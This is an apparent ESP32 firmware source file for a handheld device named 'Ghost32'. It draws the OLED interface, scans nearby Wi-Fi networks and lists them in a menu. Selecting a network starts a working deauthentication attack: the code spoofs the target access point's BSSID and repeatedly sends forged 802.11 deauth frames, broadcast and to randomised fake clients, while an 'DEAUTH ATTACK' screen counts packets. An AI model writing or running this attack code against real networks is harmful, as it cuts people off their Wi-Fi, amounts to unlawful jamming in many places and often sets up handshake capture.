#include "ui.h"
#include "icon.h"
#include <WiFi.h>
#include "esp_wifi.h"

U8G2_SSD1306_128X64_NONAME_F_HW_I2C u8g2(U8G2_R0, /* reset=*/U8X8_PIN_NONE);

UIState ui = {HOME, 0, 0};
volatile bool needsRedraw = true;

const char *wifiMenu[] = {"Scan Networks"};
const int wifiMenuSize = 1;

const int lineHeight = 12;
const int visibleRows = 4;
const int textMargin = 4;

extern int scanCount;
extern String scanSSIDs[64];
extern String scanBSSIDs[64];
extern int scanChannels[64];

extern void setAPForAttack(int channel, uint8_t* spoof_mac, const char *apname = "ghost32");

#include "attack_frames.h"

// ===========================================================
//                     BOOT ANIMATION
// ===========================================================
void showBootAnimation()
{
  u8g2.clearBuffer();
  u8g2.drawXBM(0, 0, 128, 64, skull_bitmap);
  u8g2.sendBuffer();
  delay(3000);
  u8g2.clearBuffer();
  u8g2.sendBuffer();
}


// ===========================================================
//                     DISPLAY RENDERING
// ===========================================================
void drawUI()
{

  u8g2.setFont(u8g2_font_6x10_tf);
  u8g2.setDrawColor(1);

  switch (ui.currentScreen)
  {
  case HOME:
  {
    // Center skull and status icons (battery/wifi) on top-right
    // If you have skull bitmap use drawBitmap with correct width/height
    u8g2.drawXBM(0, 0, 128, 64, skull_bitmap);
    u8g2.drawStr(0, 10, "Ghost32");

    int battW = 14, battH = 8;
    int battX = SCREEN_WIDTH - battW - 2;
    int battY = 0;
    u8g2.drawFrame(battX, battY, battW, battH);
    u8g2.drawBox(battX + battW, battY + 2, 2, 4);
    u8g2.drawBox(battX + 2, battY + 2, 10, 4);

    int wifiW = 11;
    int wifiBaseY = 8;
    int wifiX = battX - wifiW - 2;
    u8g2.drawBox(wifiX + 0, wifiBaseY - 2, 2, 2);
    u8g2.drawBox(wifiX + 3, wifiBaseY - 4, 2, 4);
    u8g2.drawBox(wifiX + 6, wifiBaseY - 6, 2, 6);
    u8g2.drawBox(wifiX + 9, wifiBaseY - 8, 2, 8);
    break;
  }

  case WIFI_MENU:
    u8g2.drawStr(0, 10, "Wi-Fi Menu:");
    drawMenu(wifiMenu, wifiMenuSize);
    break;

  case SCAN_WIFI:
  {
    // SCAN + ATTACK logic local to this screen
    static bool scanning = true;
    static bool attacking = false;
    static unsigned long lastAttackTime = 0;
    static unsigned long packets_sent = 0;
    static uint8_t targetBSSID[6] = {0};
    static String targetSSID = "";
    static int targetChannel = 1;

    // Rescan flag controlled by CENTER press (handled later in this block)
    if (scanning)
    {
      // Show scanning text
      u8g2.clearBuffer();
      u8g2.drawStr(0, 10, "Scanning...");
      u8g2.sendBuffer();

      // Perform scan in STA mode
      esp_wifi_set_promiscuous(false);
      esp_wifi_stop();
      delay(100);
      esp_wifi_set_mode(WIFI_MODE_STA);
      esp_wifi_start();
      delay(200);

      scanCount = WiFi.scanNetworks();
      Serial.printf("Found %d networks\n", scanCount);

      for (int i = 0; i < scanCount && i < 64; i++)
      {
        scanSSIDs[i] = WiFi.SSID(i);
        scanBSSIDs[i] = WiFi.BSSIDstr(i);
        scanChannels[i] = WiFi.channel(i);
      }

      WiFi.scanDelete();

      // Switch back to neutral state (AP disabled until attack)
      esp_wifi_stop();
      delay(100);
      esp_wifi_set_mode(WIFI_MODE_NULL);
      delay(50);

      ui.selectedIndex = 0;
      ui.topIndex = 0;
      scanning = false;
      attacking = false;
      packets_sent = 0;
    }

    // If currently attacking: show attack screen and send frames periodically
    if (attacking)
    {
      unsigned long now = millis();
      if (now - lastAttackTime > 120)
      {
        // Build & send deauth frames (broadcast + fake client)
        if (targetChannel < 1 || targetChannel > 14)
          targetChannel = 1;
        esp_wifi_set_channel(targetChannel, WIFI_SECOND_CHAN_NONE);
        delay(2);
        uint8_t frame[26];
        memcpy(frame, deauth_frame_template, 26);

        // Source & BSSID are AP
        memcpy(&frame[10], targetBSSID, 6);
        memcpy(&frame[16], targetBSSID, 6);

        // Type 1: Broadcast
        memset(&frame[4], 0xFF, 6);
        esp_wifi_80211_tx(WIFI_IF_AP, frame, 26, false);
        delay(1);

        // Type 2: Fake client
        uint8_t fake_client[6];
        memcpy(fake_client, targetBSSID, 6);
        fake_client[5] = random(0, 255);
        memcpy(&frame[4], fake_client, 6);
        esp_wifi_80211_tx(WIFI_IF_AP, frame, 26, false);

        packets_sent++;
        lastAttackTime = now;
      }

      // Render attack screen with explicit line spacing
      u8g2.clearBuffer();
      u8g2.setFont(u8g2_font_6x10_tf);
      const int lineHeight = 12;
      int y = 10;

      u8g2.drawStr(0, y, "DEAUTH ATTACK");
      y += lineHeight;

      String ss = targetSSID.length() ? targetSSID.substring(0, 20) : String("Target");
      u8g2.drawStr(0, y, ss.c_str());
      y += lineHeight;

      char buf[32];
      snprintf(buf, sizeof(buf), "Ch:%d  Pkts:%lu", targetChannel, packets_sent);
      u8g2.drawStr(0, y, buf);
      y += lineHeight;

      u8g2.drawStr(0, y, "[");
      int dots = (millis() / 200) % 10;
      for (int i = 0; i < dots; ++i)
        u8g2.drawStr(6 + i * 6, y, "=");
      u8g2.drawStr(6 + 10 * 6, y, "]");

      u8g2.sendBuffer();

      // Attack-side button handling (quick check, non-blocking)
      if (isButtonPressed(BUTTON_LEFT))
      {
        attacking = false;
        packets_sent = 0;
        // stop AP/promiscuous for safety
        esp_wifi_set_promiscuous(false);
        esp_wifi_stop();
        esp_wifi_set_mode(WIFI_MODE_NULL);
        delay(50);
      }

      // keep drawUI active while attacking for animation
      break;
    } // end attacking

    // If not attacking: show list of scanned networks
    u8g2.setFont(u8g2_font_6x10_tf);
    u8g2.drawStr(0, 10, "Wi-Fi Networks:");

    if (scanCount == 0)
    {
      u8g2.drawStr(0, 22, "No networks found.");
    }
    else
    {
      int perPage = visibleRows; // 4
      int startY = 24;
      for (int i = 0; i < perPage; i++)
      {
        int idx = ui.topIndex + i;
        if (idx >= scanCount)
          break;
        int y = startY + i * 13;

        if (idx == ui.selectedIndex)
        {
          u8g2.setDrawColor(1);
          u8g2.drawBox(0, y - 10, SCREEN_WIDTH, 12);
          u8g2.setDrawColor(0);
        }
        else
        {
          u8g2.setDrawColor(1);
        }

        String ssid = scanSSIDs[idx];
        if (ssid.length() > 18)
          ssid = ssid.substring(0, 18) + "...";
        u8g2.drawStr(2, y, ssid.c_str());
        u8g2.setDrawColor(1); // Reset color
      }
    }

    // LIST button handling: up/down/center/right/left (with per-button debounce)
    static unsigned long lastBtn = 0;
    static unsigned long lastTopPress = 0;
    static unsigned long lastBottomPress = 0;
    static unsigned long lastCenterPress = 0;
    static unsigned long lastLeftPress = 0;
    static unsigned long lastRightPress = 0;

    const unsigned long pressCooldown = 300; // 300 ms between valid presses
    unsigned long now = millis();

    auto canPress = [&](unsigned long &lastTime) -> bool
    {
      if (now - lastTime >= pressCooldown)
      {
        lastTime = now;
        return true;
      }
      return false;
    };

    if (now - lastBtn > 100) // general debounce spacing
    {
      if (isButtonPressed(BUTTON_TOP) && canPress(lastTopPress))
      {
        if (ui.selectedIndex > 0)
        {
          ui.selectedIndex--;
          if (ui.selectedIndex < ui.topIndex)
            ui.topIndex = ui.selectedIndex;
          needsRedraw = true;
        }
      }
      else if (isButtonPressed(BUTTON_BOTTOM) && canPress(lastBottomPress))
      {
        if (ui.selectedIndex < scanCount - 1)
        {
          ui.selectedIndex++;
          if (ui.selectedIndex >= ui.topIndex + visibleRows)
            ui.topIndex = ui.selectedIndex - (visibleRows - 1);
          needsRedraw = true;
        }
      }
      else if (isButtonPressed(BUTTON_CENTER) && canPress(lastCenterPress))
      {
        // trigger rescan
        scanning = true;
        attacking = false;
        packets_sent = 0;
        needsRedraw = true;
      }
      else if (isButtonPressed(BUTTON_LEFT) && canPress(lastLeftPress))
      {
        // go back to Wi-Fi menu
        scanning = true;
        attacking = false;
        ui.currentScreen = WIFI_MENU;
        needsRedraw = true;
      }
      else if (isButtonPressed(BUTTON_RIGHT) && canPress(lastRightPress) && scanCount > 0)
      {
        // Start attack on selected network
        targetSSID = scanSSIDs[ui.selectedIndex];
        targetChannel = scanChannels[ui.selectedIndex];

        sscanf(scanBSSIDs[ui.selectedIndex].c_str(),
               "%2hhx:%2hhx:%2hhx:%2hhx:%2hhx:%2hhx",
               &targetBSSID[0], &targetBSSID[1], &targetBSSID[2],
               &targetBSSID[3], &targetBSSID[4], &targetBSSID[5]);

        setAPForAttack(targetChannel, targetBSSID, "ghost32");

        attacking = true;
        packets_sent = 0;
        lastAttackTime = millis();
        needsRedraw = true;
      }

      lastBtn = now;
    }

    break;
  }
    // end SCAN_WIFI
  }

} // end drawUI

// ===========================================================
// helper menu draw
// ===========================================================
void drawMenu(const char **items, int total)
{
  int startY = 24;
  for (int i = 0; i < visibleRows; i++)
  {
    int itemIndex = ui.topIndex + i;
    if (itemIndex >= total)
      break;

    int y = startY + i * lineHeight;

    if (itemIndex == ui.selectedIndex)
    {
      u8g2.setDrawColor(1);
      u8g2.drawBox(0, y - 10, SCREEN_WIDTH, lineHeight);
      u8g2.setDrawColor(0);
    }
    else
    {
      u8g2.setDrawColor(1);
    }
    u8g2.drawStr(textMargin, y, items[itemIndex]);
    u8g2.setDrawColor(1);
  }
}
